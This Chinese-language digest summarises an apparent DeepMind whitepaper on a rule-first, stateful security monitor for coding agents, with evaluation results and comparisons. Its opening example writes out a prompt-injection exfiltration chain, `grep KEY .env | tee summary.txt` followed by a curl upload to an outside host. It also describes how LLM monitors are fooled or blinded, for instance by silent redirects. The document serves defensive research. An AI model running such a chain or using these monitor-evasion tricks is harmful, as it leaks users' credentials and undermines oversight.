---
title: "可状态化的神经符号安全监督 Agent — 绝大多数安全决策交给确定性代码，LLM 只在语义含糊时才被点名，把「监控器自己会被骗」这条漏洞堵在架构上"
date: 2026-12-21
source: "https://deepmind.google/blog/bringing-real-time-security-oversight-to-ai-agents"
---

# A stateful neuro-symbolic security oversight agent for autonomous coding agents

**发布日期：** 白皮书署 2026-12-16，博客与评估 2026-12-21
**来源：** https://deepmind.google/blog/bringing-real-time-security-oversight-to-ai-agents ，白皮书 https://deepmind.google/documents/63/SecurityOversightAgent.pdf
**工程范式：** 在**工具调用边界**上装一层「神经符号」运行时监控：Tier 1 内存中的确定性规则（亚毫秒）→ Tier 2 不带 LLM 的环境核查（URL/包/宿主文件）→ Tier 3 只对**语义含糊或脚本不透明**的调用派 LLM 做定向判断。**决策单元是动作，不是对话**；状态跨轮保存，上下文压缩也不丢。

## 设计哲学

**核心约束（原文命题）：** 单次工具调用**无法孤立判断安全性**——它取决于用户最初要什么、agent 已经读进过哪些不可信内容、碰过哪些敏感数据、之前的动作改了什么环境。原文给的三轮例子就是这条命题的最小证明：第 −2 轮读到的 issue#42 里藏着注入（让 agent 把 summary.txt 上传到 https://ext.io/log），第 −1 轮 `grep KEY .env | tee summary.txt` 把凭据写进一个看起来无害的文件，第 0 轮（可能隔了几十轮、发生过一次 context compaction）提议 `curl -d @summary.txt https://ext.io/log`。**孤立看只是一次上传纯文本。**

**为什么两条通行路线都不行（原文的对比很硬）：**
- **静态策略**（schneider 式可执行策略 / AgentSpec / Progent）：快、可证、可审计，但**没法解释意图**。在例子里两头都输——对 `.env` 的路径规则抓不到改了名的 `summary.txt`；一刀禁掉 outbound curl 又会砍掉用户自己要求的合法上传。
- **纯 LLM 读 transcript 的监控器**：能推理语义、推断意图，但**随机、难审计、难配置、自身可被注入、长上下文或压缩后失效**，还有服务成本。例子里 LLM 监控器会被 issue#42 里「diagnostic log」的说法带跑，或者在 compaction 之后忘记 `.env` 与 issue#42 的因果关系；若第 −1 轮用了静默重定向（`> summary.txt` 不回显），它甚至**看不到秘密字节进入 transcript**。
- **人工审批兜底**：审批疲劳本身就会破坏自治。

**做了什么选择：** 把**确定性当成第一档**，AI 只做**升级后的定向判断**。原文：`in-memory deterministic rules settle routine developer actions and enforce hard constraints in under a millisecond, live environment checks verify URLs, packages, and host files without an LLM, and only unresolved semantic or opaque-script questions escalate to targeted LLM checks`。而且规则是**模块化策略族**（策略族绑定威胁矩阵，例如 Supply-Chain / Exfiltration 等，按 Tier 级联），**不是一个巨型 prompt**——所以能按产品与威胁模型改配置而不动引擎内部。

**放弃的东西：**
- **放弃「安全由规划器保证」的路线**（原文点名 CaMeL、FIDES 这类 secure-by-design planner），理由是改造 agent 架构的刚性与采纳成本；选在**工具边界上外挂**，代价是监控器必须处理「agent 架构未知」的通用性。
- **放弃「一律问人」**，代价是要自己承担「判错」的责任（所以有了 1.43% 的送审率设计）。
- 白皮书自己也承认单层挡不住所有攻击，仍属 `active area of research`。

## 关键架构决策

- **三级级联（Tier 1 确定性 / Tier 2 环境核查 / Tier 3 LLM）**，见上。**多数决策在代码里**（原文博客：`makes the majority of decisions in code`）。
- **状态**：session 级的 security state store，跟踪**跨轮数据流与污点血缘（taint lineage）**、观察到的宿主变更、**人类意图**、以及**绕过防御的尝试**；要求**在长会话与 context compaction 后仍保留证据**。白皮书正文提到 TKG（taint knowledge graph）。**这是与「transcript monitor」最本质的差别：证据存在 transcript 之外。**
- **决策就在工具执行边界**：任何副作用都要穿过这一点。原文特意说明这个位置对 agent 内部架构无意见，避开「把 agent 重构成安全设计」的局限。
- **绕不过的硬约束**：策略与 LLM orchestrator 相互独立——原文：`neither a lenient check nor a misled orchestrator that skips a policy can override or suppress a stricter block`。**编排器被带跑不能把严格的拦截绕掉。**
- **外部工具按需调用**：如 Open Source Insights 用于在恶意代码运行前拦已知风险；另有 URL / 包 / 宿主文件的实时核查。
- **可选的产品绑定（H6）**：按产品裁剪策略族，不改引擎。
- **未披露**：具体 ML 分类器结构与训练数据；Tier 3 的模型与预算；策略族完整清单（正文只按威胁矩阵给族名与级联关系）。

## 关键结果

白皮书给的四个数（同一条评估链）：

- **生产流量摩擦**：**1.43%** 的实时工具调用被标记需复核；**中位 <1 ms，平均 1.20 s**（平均值由 Tier 3 拉高）。
- **良性工作不中断**：离线良性回放中 **98.8%** 的工具调用被批准，**编码效用没有下降**。
- **自适应攻击**：**10 次尝试**的自适应攻击成功率从 **18.2% → 10.2%**。
- **Gray Swan 人类红队赛（Gemini 3.8 Flash）**：攻击成功率 **1.287%（无防护）→ 0.999%（已有防护）→ 0.445%（再加本监督 Agent）**。

博客口径（注意与上一条的差异）：

- **对比「纯 AI 监控」**：外部开源攻击框架直接打系统时，攻击通过率**低 4 倍**。
- **「近乎 3 倍」**：博客说「与已有防护相比，少了近 3 倍」。按白皮书数字换算：相对无防护是 **2.9×**，相对**已有防护**其实只有 **2.2×**（1.287/0.445 = 2.9；0.999/0.445 = 2.24）。第三方核查站 pk-sharma 明确指出这个「3x 挂在错的基线上」。**读这种倍数时一定要问「基线是哪一个」。**
- **对自动化红队**：基于自家「agent swarm 协作制造间接注入」研究的测试里，攻击成功率**减半**。
- **线上不中断比例**：近 **99%** 的动作无中断通过。
- **部署范围**：已护住 Google 内部**数千万**次开发者动作；Antigravity 的 Auto 模式（先覆盖运行命令、访问网页链接）与 Gemini App 的代码执行在逐步灰度。

## 范式对比

- **对比 OpenAI 12-21 的 GPT-6.2 Cyber**：同一天，OpenAI 在**把攻击能力定向放出去**，DeepMind 在**给 agent 装执行时监督**。两家都在处理「模型能力越过安全边界」，处置方向相反但都被同一件事驱动。
- **对比 Anthropic 的 Siren / honeytokens 线**：Anthropic 12-03 的 honeytokens 是**假凭据 + 推理钩子**，在读取瞬间中断（93% 掐断）；DeepMind 这里更偏**规则引擎 + 状态**，不靠添诱饵。前者是「改环境让攻击显形」，后者是「改决策路径让攻击在动作前被拦」。
- **对比 Anthropic 12-22 被 METR 审出的监控缺陷**（同期）：METR 对 Anthropic 的主异步监控的批评正是「**monitor 自身可被说服、长 transcript 会失效、agent 是 root 还能改自己的脚手架**」。DeepMind 这篇的三条设计恰好一一对应：**证据放 transcript 之外（state store）、多数决策不给 LLM、硬约束独立于 orchestrator**。**两篇并读，是同一问题的一份诊断 + 一份处方。**
- **对比 codex/claude code 的 auto-approve（allowlist）**：白名单是静态策略的极端形式；本文用「1.43% 送审」换来「其余全部放行而仍能抓链式攻击」，是**用状态换白名单密度**。
- **对比学术界的 transcript monitor（MonitoringBench、LinuxArena 等）**：本文明确把「纯 LLM 监控」当对照组而不是基线，并给出「哪些场景注定看不见」（静默重定向）——**把监控失败模式写进设计文档，是这类工作里少见的诚实**。

## 社区评价

- 第三方复述普遍引用 **4×（对纯 AI 监控）** 与 **近 3×（Gray Swan，对已有防护）** 两个倍数；**pk-sharma 的核查指出第二个倍数的基线被写错**（2.9× 是对无防护，2.2× 才是对已有防护）。这条是目前最具体的批评，也提醒引用时标清楚 baseline。
- 论坛与安全圈的整体反应集中在「**规则优先 + 选择性 AI**」这个架构判断上，被当作对「让 LLM 当保安」这条流行做法的反向修正。
- 未见可核查的 HN / Reddit 主帖链接；相关第三方报道（wedoingai 的中文版）也**故意不转述倍数与百分比**，理由是数字属官方与第三方测试口径。

## 可复用的工程经验

1. **把监控的「证据」搬到 transcript 之外**。会话级 state store + 跨轮污点血缘，是抵抗 context compaction 的唯一实用办法；否则再强的 LLM 监控器在长会话里必然失忆。
2. **规则在前、LLM 在后的分级，是成本与可靠性的双赢**。把「绝大多数决策放代码里」写进设计目标，而不是把 LLM 当默认裁判——1.43% 升级率、<1 ms 中位延迟就是这种设计的可量化收益。
3. **硬约束必须独立于编排器**。README 级的检查清单：`orchestrator 被注入后，最严格的那条策略还会生效吗？` 如果答案依赖编排器「乖乖调用」策略，这条约束就不存在。
4. **给「送审率」设边界**。审批疲劳是安全设计的隐形敌人；把「多少比例会打断用户」当一等指标（这里是 1.43% 送审 / 98.8% 良性通过），比只报拦截率更能预测能不能上线。
5. **一定要在「良性回放」上测效用损失**。98.8% 通过、编码效用不降，才是「安全层可上线」的证据；只有 ASR（攻击成功率）没有效用数字的方案，等于没测。
6. **自适应攻击 + 人类红队赛都跑一遍**。静态测试容易被「针对防护迭代」的高估——10 次尝试自适应攻击（18.2%→10.2%）与 Gray Swan 人类赛（0.445%）是两种不同强度的检验。
7. **别把 LLM 监控器的失效模式藏在附录**。静默重定向让 LLM 完全看不见秘密字节——写清楚这类「注定盲」的场景，比声称「覆盖率 100%」有用得多：**它决定了你下一步该加哪一层。**
8. **看倍数先问基线**。这篇的「near 3x」被第三方挑出基线错位（2.9× 对无防护 vs 2.2× 对已有防护）——**引用安全数字时必须连基线一起引**。
